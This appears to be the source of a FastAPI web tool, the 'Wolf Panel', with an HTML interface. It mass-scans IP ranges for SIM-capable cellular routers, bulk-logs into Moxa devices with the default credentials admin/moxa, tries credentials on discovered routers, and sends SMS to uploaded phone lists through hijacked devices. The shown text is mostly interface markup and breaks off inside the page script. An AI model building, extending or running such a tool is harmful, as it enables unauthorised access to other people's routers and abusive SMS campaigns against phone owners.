import ipaddress
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from concurrent.futures import ThreadPoolExecutor, as_completed
import asyncio, base64, csv, io, json, os, socket, tempfile, uuid
from datetime import datetime
from fastapi import FastAPI, UploadFile, File, Form, HTTPException
from fastapi.responses import HTMLResponse, StreamingResponse, FileResponse, RedirectResponse, JSONResponse
from playwright.async_api import async_playwright

app = FastAPI(title="Renderotp")
BASE_TMP = tempfile.gettempdir()
SHOT_DIR = os.path.join(BASE_TMP, "renderotp_shots")
os.makedirs(SHOT_DIR, exist_ok=True)

def _load(p):
    if os.path.exists(p):
        try:
            with open(p, "r", encoding="utf-8") as f: return json.load(f)
        except Exception: pass
    return {}

def _save(p, d):
    try:
        with open(p, "w", encoding="utf-8") as f: json.dump(d, f, ensure_ascii=False)
    except Exception: pass

MOXA_JOBS = _load(os.path.join(BASE_TMP, "moxa_jobs.json"))
MOXA_SMS_JOBS = _load(os.path.join(BASE_TMP, "moxa_sms_jobs.json"))
RANGE_JOBS = _load(os.path.join(BASE_TMP, "range_jobs.json"))
ROUTER_JOBS = _load(os.path.join(BASE_TMP, "router_jobs.json"))

def _save_moxa(): _save(os.path.join(BASE_TMP, "moxa_jobs.json"), MOXA_JOBS)
def _save_moxa_sms(): _save(os.path.join(BASE_TMP, "moxa_sms_jobs.json"), MOXA_SMS_JOBS)
def _save_range(): _save(os.path.join(BASE_TMP, "range_jobs.json"), RANGE_JOBS)
def _save_router(): _save(os.path.join(BASE_TMP, "router_jobs.json"), ROUTER_JOBS)

URL_SHOT_JOBS = _load(os.path.join(BASE_TMP, "url_shot_jobs.json"))
def _save_url_shot(): _save(os.path.join(BASE_TMP, "url_shot_jobs.json"), URL_SHOT_JOBS)

LUCI_SCAN_JOBS = _load(os.path.join(BASE_TMP, "luci_scan_jobs.json"))
def _save_luci_scan(): _save(os.path.join(BASE_TMP, "luci_scan_jobs.json"), LUCI_SCAN_JOBS)

BCS_SCAN_JOBS = _load(os.path.join(BASE_TMP, "bcs_scan_jobs.json"))
def _save_bcs_scan(): _save(os.path.join(BASE_TMP, "bcs_scan_jobs.json"), BCS_SCAN_JOBS)

# ===== WOLF SCANNER (Sniffing Wolf) =====
try:
    from fingerprints import match_fingerprints as _wolf_match_fp, FINGERPRINTS as _WOLF_FP_DB
    _WOLF_FP_AVAILABLE = True
except ImportError:
    _wolf_match_fp = None
    _WOLF_FP_DB = {}
    _WOLF_FP_AVAILABLE = False

WOLF_SCAN_JOBS = _load(os.path.join(BASE_TMP, "wolf_scan_jobs.json"))
def _save_wolf_scan(): _save(os.path.join(BASE_TMP, "wolf_scan_jobs.json"), WOLF_SCAN_JOBS)

for _wjid, _wjob in list(WOLF_SCAN_JOBS.items()):
    if _wjob.get("status") == "running":
        _wjob["status"] = "stopped"
        _wjob["error"] = "interrupted by restart"
_save_wolf_scan()

WOLF_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
WOLF_PATHS = ["/", "/cgi", "/login.html", "/index.html", "/cgi-bin/sms_send", "/api/sms/", "/rpc"]





for _jid, _job in list(ROUTER_JOBS.items()):
    if _job.get("status") == "running":
        _job["status"] = "stopped"; _job["error"] = "interrupted"
_save_router()

ROUTER_KEYWORDS = {
    "4g router": 5, "3g router": 5, "lte router": 5, "cellular router": 5,
    "sim router": 5, "mobile router": 5, "4g modem": 5, "3g modem": 5,
    "lte modem": 5, "cellular modem": 5, "cellular gateway": 5,
    "4g gateway": 5, "lte gateway": 5, "oncell": 5, "sim card": 5,
    "sim-card": 5, "simcard": 5, "usim": 5, "imsi": 5, "imei": 5,
    "iccid": 5, "4g-lte": 5, "lte-a": 5, "teltonika": 4, "robustel": 4,
    "cradlepoint": 4, "peplink": 4, "sierra wireless": 4, "moxa": 3,
    "4g": 2, "3g": 2, "lte": 2, "cellular": 2, "wwan": 2, "hspa": 2,
    "umts": 2, "router": 2, "modem": 2, "gateway": 2, "apn": 1, "sim": 1,
}
ROUTER_THRESHOLD = 4

INDEX_HTML = r'''<!DOCTYPE html>
<html dir="rtl" lang="ar">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>As3ad · Wolf Panel</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700&display=swap" rel="stylesheet">
<style>
:root{
  --bg-0:#050508;--bg-1:#0a0a12;--bg-2:#0d0d14;--bg-3:#13131c;
  --border:rgba(0,255,157,.15);--border-2:rgba(255,255,255,.06);
  --text:#e8e8ee;--text-dim:#a8a8b8;--muted:#5a5a6a;
  --primary:#00ff9d;--primary-glow:rgba(0,255,157,.3);--primary-dim:rgba(0,255,157,.1);
  --cyan:#22d3ee;--pink:#f472b6;--orange:#f59e0b;--red:#ff3860
}
*{box-sizing:border-box}
html,body{background:var(--bg-0);color:var(--text);font-family:'Cairo',sans-serif;min-height:100vh;margin:0;padding:0;overflow-x:hidden}
body{padding:20px;background-image:linear-gradient(rgba(0,255,157,.02) 1px,transparent 1px),linear-gradient(90deg,rgba(0,255,157,.02) 1px,transparent 1px),radial-gradient(ellipse at 50% 0%,rgba(0,255,157,.06),transparent 50%),radial-gradient(ellipse at 100% 100%,rgba(34,211,238,.05),transparent 50%);background-size:40px 40px,40px 40px,100% 100%,100% 100%;background-attachment:fixed}
.container{width:100%;max-width:1200px;margin:0 auto}
.header{display:flex;align-items:center;justify-content:space-between;margin-bottom:30px;padding:20px 24px;background:rgba(13,13,20,.6);border:1px solid var(--border);border-radius:16px;backdrop-filter:blur(10px);box-shadow:0 0 30px rgba(0,255,157,.05)}
.header h1{font-family:'JetBrains Mono',monospace;font-size:24px;font-weight:700;letter-spacing:2px;margin:0;background:linear-gradient(135deg,var(--primary),var(--cyan));-webkit-background-clip:text;-webkit-text-fill-color:transparent;text-shadow:0 0 30px var(--primary-glow)}
.logout-btn{padding:8px 16px;background:rgba(255,56,96,.1);border:1px solid rgba(255,56,96,.3);color:#ff6b8a;border-radius:8px;text-decoration:none;font-size:13px;font-weight:600;font-family:'JetBrains Mono',monospace;transition:all .2s}
.logout-btn:hover{background:rgba(255,56,96,.2);box-shadow:0 0 20px rgba(255,56,96,.3)}
.tabs{display:flex;gap:8px;margin-bottom:20px;overflow-x:auto;padding-bottom:8px;scrollbar-width:thin}
.tabs::-webkit-scrollbar{height:6px}
.tabs::-webkit-scrollbar-thumb{background:var(--border);border-radius:3px}
.tab-btn{padding:12px 20px;background:rgba(13,13,20,.6);border:1px solid var(--border-2);color:var(--text-dim);border-radius:12px;cursor:pointer;font-family:'Cairo',sans-serif;font-weight:600;font-size:14px;white-space:nowrap;transition:all .2s}
.tab-btn:hover{background:rgba(13,13,20,.9);color:var(--text);border-color:var(--border)}
.tab-btn.active{background:var(--primary-dim);border-color:var(--primary);color:var(--primary);box-shadow:0 0 20px var(--primary-glow)}
.tab-btn.insp.active{background:rgba(16,185,129,.15);border-color:#10b981;color:#10b981;box-shadow:0 0 20px rgba(16,185,129,.3)}
.tab-btn.luci.active{background:rgba(6,182,212,.15);border-color:#06b6d4;color:#06b6d4;box-shadow:0 0 20px rgba(6,182,212,.3)}
.tab-btn.bcs.active{background:rgba(245,158,11,.15);border-color:#f59e0b;color:#f59e0b;box-shadow:0 0 20px rgba(245,158,11,.3)}
.tab-btn.wolf.active{background:rgba(236,72,153,.15);border-color:#ec4899;color:#ec4899;box-shadow:0 0 20px rgba(236,72,153,.3)}
.sub-tabs{display:flex;gap:4px;margin-bottom:20px;background:rgba(0,0,0,.3);padding:4px;border-radius:10px;border:1px solid var(--border-2)}
.sub-tab-btn{flex:1;padding:10px;background:transparent;border:none;color:var(--muted);font-family:'Cairo',sans-serif;font-weight:600;font-size:13px;cursor:pointer;border-radius:6px;transition:all .2s}
.sub-tab-btn:hover{color:var(--text-dim)}
.sub-tab-btn.active{background:var(--primary-dim);color:var(--primary);box-shadow:0 0 15px var(--primary-glow)}
.card{background:rgba(13,13,20,.7);backdrop-filter:blur(10px);border:1px solid var(--border);border-radius:16px;padding:24px;margin-bottom:20px;display:none;box-shadow:0 0 40px rgba(0,255,157,.03),inset 0 1px 0 rgba(255,255,255,.03)}
.card.active{display:block;animation:slideUp .3s ease}
@keyframes slideUp{from{opacity:0;transform:translateY(10px)}to{opacity:1;transform:translateY(0)}}
h2{font-family:'JetBrains Mono',monospace;font-size:16px;margin-top:0;margin-bottom:16px;color:var(--primary);letter-spacing:1px}
label{display:block;margin-bottom:6px;color:var(--text-dim);font-size:12px;font-weight:600;text-transform:uppercase;letter-spacing:.5px}
input,button,textarea{font-family:inherit}
input[type=text],input[type=number],input[type=password],input[type=file],textarea{width:100%;padding:11px 14px;margin-bottom:14px;background:rgba(0,0,0,.4);border:1px solid var(--border-2);border-radius:8px;color:var(--text);font-size:13px;font-family:'JetBrains Mono',monospace;transition:all .2s;outline:none}
input:focus,textarea:focus{border-color:var(--primary);box-shadow:0 0 0 3px var(--primary-dim)}
input::placeholder,textarea::placeholder{color:var(--muted)}
.grid-3{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:12px}
.grid-2{display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:12px}
.btn{width:100%;padding:12px;border:none;border-radius:8px;font-family:'JetBrains Mono',monospace;font-weight:700;font-size:13px;cursor:pointer;transition:all .2s;letter-spacing:1px;text-transform:uppercase}
.btn:disabled{opacity:.5;cursor:not-allowed}
.btn-blue{background:linear-gradient(135deg,#0ea5e9,#0284c7);color:#fff;box-shadow:0 0 20px rgba(14,165,233,.3)}
.btn-blue:hover:not(:disabled){box-shadow:0 0 30px rgba(14,165,233,.6);transform:translateY(-1px)}
.btn-purple{background:linear-gradient(135deg,#8b5cf6,#6d28d9);color:#fff;box-shadow:0 0 20px rgba(139,92,246,.3)}
.btn-purple:hover:not(:disabled){box-shadow:0 0 30px rgba(139,92,246,.6);transform:translateY(-1px)}
.btn-green{background:linear-gradient(135deg,#10b981,#059669);color:#fff;box-shadow:0 0 20px rgba(16,185,129,.3)}
.btn-green:hover:not(:disabled){box-shadow:0 0 30px rgba(16,185,129,.6);transform:translateY(-1px)}
.btn-red{background:linear-gradient(135deg,#ef4444,#b91c1c);color:#fff;box-shadow:0 0 20px rgba(239,68,68,.3)}
.btn-red:hover:not(:disabled){box-shadow:0 0 30px rgba(239,68,68,.6);transform:translateY(-1px)}
.status-box{padding:12px 14px;background:rgba(0,0,0,.4);border-radius:8px;margin-top:12px;font-size:13px;display:none;border-right:3px solid var(--primary);font-family:'JetBrains Mono',monospace;color:var(--text-dim)}
.progress-wrap{height:6px;background:rgba(255,255,255,.05);border-radius:3px;margin:12px 0;overflow:hidden}
.progress-bar{height:100%;width:0%;background:linear-gradient(90deg,var(--primary),var(--cyan));transition:width .3s ease;box-shadow:0 0 10px var(--primary-glow)}
.progress-bar.purple{background:linear-gradient(90deg,#8b5cf6,#ec4899);box-shadow:0 0 10px rgba(139,92,246,.5)}
.table-container{max-height:420px;overflow-y:auto;margin-top:12px;border-radius:10px;border:1px solid var(--border-2);background:rgba(0,0,0,.2)}
table{width:100%;border-collapse:collapse;text-align:right;font-size:12px;font-family:'JetBrains Mono',monospace}
th{background:rgba(0,0,0,.5);padding:10px 12px;color:var(--primary);position:sticky;top:0;font-weight:700;font-size:11px;text-transform:uppercase;letter-spacing:.5px;border-bottom:1px solid var(--border)}
td{padding:8px 12px;border-bottom:1px solid var(--border-2);color:var(--text-dim)}
tr:hover td{background:rgba(0,255,157,.03)}
.badge{display:inline-block;padding:3px 8px;border-radius:12px;font-size:10px;font-weight:700;font-family:'JetBrains Mono',monospace}
.badge-success{background:rgba(0,255,157,.15);color:var(--primary);border:1px solid rgba(0,255,157,.3)}
.badge-fail{background:rgba(255,56,96,.15);color:#ff6b8a;border:1px solid rgba(255,56,96,.3)}
.badge-normal{background:rgba(148,163,184,.15);color:#94a3b8;border:1px solid rgba(148,163,184,.3)}
.download-link{display:inline-block;margin-top:12px;padding:8px 16px;background:rgba(0,255,157,.1);border:1px solid var(--primary);border-radius:8px;color:var(--primary);text-decoration:none;font-family:'JetBrains Mono',monospace;font-size:12px;font-weight:700;letter-spacing:.5px;transition:all .2s}
.download-link:hover{background:rgba(0,255,157,.2);box-shadow:0 0 20px var(--primary-glow)}
.router-banner{padding:16px;background:rgba(0,255,157,.08);border:2px solid var(--primary);border-radius:12px;text-align:center;margin-bottom:12px;box-shadow:0 0 30px var(--primary-glow)}
.router-list{background:rgba(0,0,0,.4);padding:12px;border-radius:10px;font-family:'JetBrains Mono',monospace;font-size:11px;max-height:250px;overflow-y:auto;white-space:pre-wrap;word-break:break-all;direction:ltr;text-align:left;border:1px solid var(--border-2);color:var(--text-dim)}
::-webkit-scrollbar{width:8px;height:8px}
::-webkit-scrollbar-track{background:rgba(0,0,0,.2)}
::-webkit-scrollbar-thumb{background:var(--border);border-radius:4px}
::-webkit-scrollbar-thumb:hover{background:var(--primary-dim)}
</style>
</head>
<body>
<div class="container">
<div class="header"><h1>🐺 AS3AD</h1><a href="/logout" class="logout-btn">Logout</a></div>

<div class="tabs">
<button class="tab-btn active" onclick="switchTab('tab-moxa',this)">🔐 Moxa</button>
<button class="tab-btn insp" onclick="switchTab('tab-insp',this)">🕵️ Inspector</button>
<button class="tab-btn luci" onclick="switchTab('tab-luci-scan',this)">📶 LuCI Scan</button>
<button class="tab-btn bcs" onclick="switchTab('tab-bcs-scan',this)">🔧 BCS SCAN</button>
<button class="tab-btn wolf" onclick="switchTab('tab-wolf-scan',this)">🐺 Wolf Scan</button>
</div>

<div id="tab-moxa" class="card active">
<div class="sub-tabs">
<button class="sub-tab-btn active" onclick="switchSub('moxa-login',this,'moxa')">🔓 Login</button>
<button class="sub-tab-btn" onclick="switchSub('moxa-sms',this,'moxa')">📱 Send SMS</button>
</div>

<div id="moxa-login" data-subcontent="moxa" style="display:block">
<h2>Moxa Login</h2>
<form id="moxaForm">
<label>Targets (IP or IP:Port):</label>
<input type="file" id="moxa_file" accept=".txt" required>
<div class="grid-2">
<div><label>Username:</label><input type="text" id="moxa_user" value="admin" required></div>
<div><label>Password:</label><input type="password" id="moxa_pass" value="moxa" required></div>
</div>
<button type="submit" id="moxaBtn" class="btn btn-purple">🔓 Login</button>
</form>
<div class="status-box" id="moxaStatus"></div>
<div id="moxaResultsContainer" style="display:none">
<div class="progress-wrap"><div class="progress-bar purple" id="moxaProgressBar"></div></div>
<p id="moxaProgressText" style="font-size:13px;color:#9ca3af"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:10px">
<span class="badge badge-success" id="moxaSuccessBadge">✅ Success: 0</span>
<span class="badge badge-fail" id="moxaFailBadge">❌ Fail: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:#9ca3af" id="moxaTotalBadge">📊 Total: 0</span>
</div>
<a id="moxaDownloadLink" class="download-link" href="#" style="display:none">📥 Download TXT</a>
<div class="table-container"><table id="moxaResultsTable">
<thead><tr><th>#</th><th>Target</th><th>Status</th><th>Reason</th></tr></thead>
<tbody></tbody></table></div>
</div>
</div>

<div id="moxa-sms" data-subcontent="moxa" style="display:none">
<h2>Send SMS via Moxa</h2>
<form id="moxaSmsForm">
<div class="grid-2">
<div><label>Targets (IP:Port):</label><input type="file" id="sms_targets" accept=".txt" required></div>
<div><label>Phones:</label><input type="file" id="sms_phones" accept=".txt" required></div>
</div>
<label>Message (text or file):</label>
<textarea id="sms_msg_text" rows="2" placeholder="Message text..."></textarea>
<input type="file" id="sms_msg_file" accept=".txt">
<div class="grid-3">
<div><label>Username:</label><input type="text" id="sms_user" value="admin" required></div>
<div><label>Password:</label><input type="password" id="sms_pass" value="moxa" required></div>
<div><label>Delay (sec):</label><input type="number" id="sms_delay" value="10" min="3" required></div>
</div>
<div style="display:flex;gap:10px">
<button type="submit" id="moxaSmsBtn" class="btn btn-purple" style="flex:1">📤 Send SMS</button>
<button type="button" id="moxaSmsStopBtn" class="btn btn-red" style="flex:1;display:none">⏹ Stop</button>
</div>
</form>
<div class="status-box" id="moxaSmsStatus"></div>
<div id="moxaSmsResultsContainer" style="display:none">
<div class="progress-wrap"><div class="progress-bar purple" id="moxaSmsProgressBar"></div></div>
<p id="moxaSmsProgressText" style="font-size:13px;color:#9ca3af"></p>
<div class="table-container"><table id="moxaSmsResultsTable">
<thead><tr><th>#</th><th>Target</th><th>Phone</th><th>Status</th><th>Note</th></tr></thead>
<tbody></tbody></table></div>
</div>
</div>
</div>

<div id="tab-insp" class="card">
<div class="sub-tabs">
<button class="sub-tab-btn active" onclick="switchSub('insp-single',this,'insp')">🔍 Single</button>
<button class="sub-tab-btn" onclick="switchSub('insp-range',this,'insp')">📡 IP Range</button>
<button class="sub-tab-btn" onclick="switchSub('insp-queue',this,'insp')">🎯 Auto Scanner</button>
<button class="sub-tab-btn" onclick="switchSub('insp-shot',this,'insp')">📸 URL Shot</button>
</div>

<div id="insp-shot" data-subcontent="insp" style="display:none">
<h2>📸 URL Screenshot</h2>
<form id="urlShotForm">
<label>URLs file:</label>
<input type="file" id="urlShotFile" accept=".txt" required>
<div class="grid-2">
<div><label>URLs per click:</label><input type="number" id="urlShotCount" value="1" min="1" max="20" required></div>
<div><label>Timeout (ms):</label><input type="number" id="urlShotTimeout" value="15000" min="5000" max="60000" required></div>
</div>
<button type="submit" id="urlShotBtn" class="btn btn-blue">📤 Upload</button>
</form>
<div class="status-box" id="urlShotStatus"></div>
<div id="urlShotResults" style="display:none">
<div class="progress-wrap"><div class="progress-bar purple" id="urlShotProgressBar" style="width:0%"></div></div>
<p id="urlShotProgress" style="font-size:13px;color:#9ca3af;margin:8px 0">0 / 0</p>
<button type="button" id="urlShotNextBtn" class="btn btn-purple" style="display:none;margin-bottom:15px">➡️ Next URL</button>
<a id="urlShotDownloadLink" class="download-link" href="#" style="display:none;margin-bottom:15px">📥 Download TXT</a>
<div id="urlShotList"></div>
</div>
</div>
<div id="insp-single" data-subcontent="insp" style="display:block">
<h2>Inspect Single Page</h2>
<form action="/inspect" method="get" target="_blank">
<label>URL:</label>
<input type="text" name="url" placeholder="example.com" required>
<button type="submit" class="btn btn-green">🔍 Inspect</button>
</form>
</div>

<div id="insp-range" data-subcontent="insp" style="display:none">
<h2>IP Range Scanner</h2>
<form id="rangeForm">
<div class="grid-2">
<div><label>Start IP:</label><input type="text" id="range_start" placeholder="192.168.1.1" value="192.168.1.1" required></div>
<div><label>End IP:</label><input type="text" id="range_end" placeholder="192.168.1.255"></div>
</div>
<div class="grid-3">
<div><label>Port:</label><input type="number" id="range_port" value="80" min="1" max="65535" required></div>
<div><label>Batch:</label><input type="number" id="range_batch" value="100" min="1" max="500" required></div>
<div><label>Concurrent:</label><input type="number" id="range_conc" value="3" min="1" max="10" required></div>
</div>
<button type="submit" id="rangeBtn" class="btn btn-blue">🚀 Start</button>
</form>
<div class="status-box" id="rangeStatus"></div>
<div id="rangeResultsContainer" style="display:none">
<div class="progress-wrap"><div class="progress-bar" id="rangeProgressBar"></div></div>
<p id="rangeProgressText" style="font-size:13px;color:#9ca3af"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:10px">
<span class="badge badge-success" id="rangeOkBadge">✅ OK: 0</span>
<span class="badge badge-fail" id="rangeFailBadge">❌ Fail: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:#9ca3af" id="rangeTotalBadge">📊 Total: 0</span>
</div>
<button id="rangeContinueBtn" class="btn btn-purple" style="display:none;margin-bottom:10px">➡️ Next Batch</button>
<a id="rangeDownloadLink" class="download-link" href="#" style="display:none;margin-bottom:10px">📥 Download TXT</a>
<div class="table-container"><table id="rangeResultsTable">
<thead><tr><th>#</th><th>IP</th><th>Port</th><th>Server</th><th>Title</th><th>Status</th><th>📸</th></tr></thead>
<tbody></tbody></table></div>
</div>
</div>

<div id="insp-queue" data-subcontent="insp" style="display:none">
<h2>🎯 Auto Router Scanner</h2>
<p style="color:#9ca3af;font-size:13px;margin-bottom:15px;">ارفع الملف — سيبدأ الفحص التلقائي، يحفظ الراوترات (SIM/4G/3G)، ويعرض ملخصاً مع زر تحميل.</p>
<form id="scanAllForm">
<label>URLs file (one per line):</label>
<input type="file" id="scanAllFile" accept=".txt" required>
<div class="grid-3">
<div><label>Timeout (ms):</label><input type="number" id="scanAllTimeout" value="10000" min="3000" max="60000" required></div>
<div><label>Concurrent:</label><input type="number" id="scanAllConc" value="3" min="1" max="5" required></div>
<div style="display:flex;align-items:flex-end"><button type="submit" id="scanAllBtn" class="btn btn-green" style="margin:0">🚀 Scan All</button></div>
</div>
</form>
<div style="margin-top:10px"><button type="button" id="scanAllStopBtn" class="btn btn-red" style="display:none">⏹ Stop</button></div>
<div class="status-box" id="scanAllStatus"></div>
<div id="scanAllResults" style="display:none">
<div class="progress-wrap"><div class="progress-bar" id="scanAllProgressBar" style="width:0%"></div></div>
<p id="scanAllProgressText" style="font-size:13px;color:#9ca3af;margin:8px 0"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:15px">
<span class="badge badge-success" id="scanAllRouterBadge">🎯 Routers: 0</span>
<span class="badge badge-fail" id="scanAllFailBadge">❌ Failed: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:#9ca3af" id="scanAllDoneBadge">✅ Done: 0</span>
</div>
<div id="scanAllSuccessBanner" class="router-banner" style="display:none">
<div style="font-size:20px;font-weight:700;color:#10b981;margin-bottom:8px">🎉 Success!</div>
<div id="scanAllSuccessText" style="color:#e2e8f0;margin-bottom:12px"></div>
<a id="scanAllDownloadBtn" class="download-link" href="#">📥 Download Router URLs (TXT)</a>
</div>
<h3 style="color:#9ca3af;font-size:14px;margin:15px 0 8px">🎯 Routers Found:</h3>
<div id="scanAllRouterList" class="router-list">(none yet)</div>
<h3 style="color:#9ca3af;font-size:14px;margin:15px 0 8px">📋 Recent Results:</h3>
<div class="table-container"><table>
<thead><tr><th>#</th><th>URL</th><th>Title</th><th>Type</th><th>Score</th></tr></thead>
<tbody id="scanAllTableBody"></tbody>
</table></div>
</div>
</div>

</div>
<div id="tab-luci-scan" class="card">
<h2>📶 LuCI Router Scanner</h2>
<p style="color:#9ca3af;font-size:13px;margin-bottom:15px;">ارفع ملف أهداف (IP:port أو CIDR) — يكتشف LuCI Cellular routers ويكتشف SMS تلقائياً.</p>
<form id="luciScanForm">
<label>IPs file — IP، IP:port، CIDR، أو IP range (a.b.c.d-e.f.g.h):</label>
<input type="file" id="luciScanFile" accept=".txt" required>
<label>Ports file — اختياري (يدمج كل IP × كل بورت، سطر لكل بورت أو مفصولة بفواصل):</label>
<input type="file" id="luciPortsFile" accept=".txt">
<div class="grid-2">
<div><label>Timeout (sec):</label><input type="number" id="luciScanTimeout" value="4.5" min="1" max="30" step="0.5" required></div>
<div><label>Threads:</label><input type="number" id="luciScanThreads" value="30" min="1" max="100" required></div>
</div>
<div style="display:flex;gap:10px">
<button type="submit" id="luciScanBtn" class="btn btn-blue" style="flex:1">🚀 Start Scan</button>
<button type="button" id="luciScanStopBtn" class="btn btn-red" style="flex:1;display:none">⏹ Stop</button>
</div>
</form>
<div class="status-box" id="luciScanStatus"></div>
<div id="luciScanResults" style="display:none">
<div class="progress-wrap"><div class="progress-bar" id="luciScanProgressBar" style="width:0%"></div></div>
<p id="luciScanProgress" style="font-size:13px;color:#9ca3af;margin:8px 0"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:15px">
<span class="badge badge-success" id="luciScanFoundBadge">📡 Found: 0</span>
<span class="badge badge-success" id="luciScanSmsBadge">📱 SMS: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:#9ca3af" id="luciScanDoneBadge">✅ Done: 0</span>
</div>
<a id="luciScanDownloadLink" class="download-link" href="#" style="display:none;margin-bottom:15px">📥 Download TXT</a>
<div class="table-container"><table id="luciScanTable">
<thead><tr><th>#</th><th>Target</th><th>Title</th><th>Reasons</th><th>SMS</th></tr></thead>
<tbody></tbody></table></div>
</div>
</div>

<div id="tab-bcs-scan" class="card">
<h2>🔧 BCS / Milesight Scanner</h2>
<p style="color:#9ca3af;font-size:13px;margin-bottom:15px;">يكتشف Milesight / BCS (UR32/UR35/UR41/UR75/UF51) ويكتشف SMS تلقائياً.</p>
<form id="bcsScanForm">
<label>IPs file — IP، CIDR، أو IP range:</label>
<input type="file" id="bcsScanFile" accept=".txt" required>
<label>Ports file — اختياري (افتراضي: 80, 443):</label>
<input type="file" id="bcsPortsFile" accept=".txt">
<div class="grid-2">
<div><label>Timeout (sec):</label><input type="number" id="bcsTimeout" value="4" min="1" max="30" required></div>
<div><label>Threads:</label><input type="number" id="bcsThreads" value="50" min="1" max="100" required></div>
</div>
<div style="display:flex;gap:10px">
<button type="submit" id="bcsScanBtn" class="btn btn-blue" style="flex:1">🚀 Start Scan</button>
<button type="button" id="bcsScanStopBtn" class="btn btn-red" style="flex:1;display:none">⏹ Stop</button>
</div>
</form>
<div class="status-box" id="bcsScanStatus"></div>
<div id="bcsScanResults" style="display:none">
<div class="progress-wrap"><div class="progress-bar" id="bcsScanProgressBar" style="width:0%"></div></div>
<p id="bcsScanProgress" style="font-size:13px;color:#9ca3af;margin:8px 0"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:15px">
<span class="badge badge-success" id="bcsFoundBadge">🔧 Found: 0</span>
<span class="badge badge-success" id="bcsSmsBadge">📱 SMS: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:#9ca3af" id="bcsDoneBadge">✅ Done: 0</span>
</div>
<a id="bcsDownloadAllLink" class="download-link" href="#" style="display:none;margin-bottom:8px">📥 Download All (TXT)</a>
<a id="bcsDownloadSmsLink" class="download-link" href="#" style="display:none;margin-bottom:15px;background:rgba(245,158,11,.2);border-color:#f59e0b">📱 Download SMS-only (TXT)</a>
<div class="table-container"><table id="bcsScanTable">
<thead><tr><th>#</th><th>Target</th><th>Scheme</th><th>Model</th><th>OEM</th><th>Version</th><th>SMS</th></tr></thead>
<tbody></tbody></table></div>
</div>
</div>

<div id="tab-wolf-scan" class="card">
<h2>🐺 Wolf Scanner — SMS-capable Cellular Routers</h2>
<p style="color:#9ca3af;font-size:13px;margin-bottom:15px;">Milesight, Huawei CPE, Draytek, TP-Link, Netgear, Sierra, Peplink, Robustel, Zyxel, Advantech + 20 more</p>
<form id="wolfScanForm">
<label>IPs file (IP / CIDR / range):</label>
<input type="file" id="wolfScanFile" accept=".txt" required>
<label>Ports file (اختياري، افتراضي: 80, 443):</label>
<input type="file" id="wolfPortsFile" accept=".txt">
<div class="grid-3">
<div><label>Timeout (sec):</label><input type="number" id="wolfTimeout" value="4" min="1" max="30" required></div>
<div><label>Threads:</label><input type="number" id="wolfThreads" value="40" min="1" max="100" required></div>
<div style="display:flex;flex-direction:column;align-items:flex-start;padding-bottom:8px;">
<label style="margin:0 0 6px 0;display:flex;align-items:center;gap:6px;cursor:pointer;"><input type="checkbox" id="wolfProbe" style="width:auto;margin:0;"><span>SMS Probe</span></label>
<label style="margin:0;display:flex;align-items:center;gap:6px;cursor:pointer;"><input type="checkbox" id="wolfCreds" style="width:auto;margin:0;"><span>Try Creds</span></label>
</div>
</div>
<div style="display:flex;gap:10px">
<button type="submit" id="wolfScanBtn" class="btn btn-blue" style="flex:1">🚀 Start Scan</button>
<button type="button" id="wolfScanStopBtn" class="btn btn-red" style="flex:1;display:none">⏹ Stop</button>
</div>
</form>
<div class="status-box" id="wolfScanStatus"></div>
<div id="wolfScanResults" style="display:none">
<div class="progress-wrap"><div class="progress-bar" id="wolfScanProgressBar" style="width:0%"></div></div>
<p id="wolfScanProgress" style="font-size:13px;color:#9ca3af;margin:8px 0"></p>
<div style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:15px">
<span class="badge badge-success" id="wolfFoundBadge">🐺 Found: 0</span>
<span class="badge" style="background:rgba(34,211,238,.15);color:#22d3ee;border:1px solid rgba(34,211,238,.3)" id="wolfCredsBadge">🔑 Creds: 0</span>
<span class="badge" style="background:rgba(255,255,255,.1);color:#9ca3af" id="wolfDoneBadge">✅ Done: 0</span>
</div>
<div id="wolfVendorSection" style="display:none;margin-bottom:15px">
<h3 style="color:#9ca3af;font-size:14px;margin-bottom:8px;">📥 تحميل حسب النوع</h3>
<a id="wolfDownloadAllLink" class="download-link" href="#" style="margin:4px;background:rgba(16,185,129,.2);border-color:#10b981">📥 All (TXT)</a>
<a id="wolfDownloadCredsLink" class="download-link" href="#" style="margin:4px;background:rgba(34,211,238,.2);border-color:#22d3ee;display:none">🔑 Creds (TXT)</a>
<div id="wolfVendorList" style="display:flex;flex-wrap:wrap;gap:8px;margin-top:10px"></div>
</div>
<div class="table-container"><table id="wolfScanTable">
<thead><tr><th>#</th><th>Target</th><th>Vendor</th><th>Score</th><th>Probe</th><th>Creds</th><th>Title</th></tr></thead>
<tbody></tbody></table></div>
</div>
</div>

</div>

<script>
function switchTab(id,btn){
  document.querySelectorAll('.tab-btn').forEach(function(b){b.classList.remove('active')});
  document.querySelectorAll('.card').forEach(function(c){c.classList.remove('active')});
  btn.classList.add('active');
  document.getElementById(id).classList.add('active');
}
function switchSub(id,btn,prefix){
  var parent = btn.parentElement.parentElement;
  parent.querySelectorAll('.sub-tab-btn').forEach(function(b){b.classList.remove('active')});
  btn.classList.add('active');
  parent.querySelectorAll('[data-subcontent="'+prefix+'"]').forEach(function(c){c.style.display='none'});
  document.getElementById(id).style.display='block';
}

(function(){
try{
  var form = document.getElementById('moxaForm'); if(!form) return;
  var btn = document.getElementById('moxaBtn');
  var st = document.getElementById('moxaStatus');
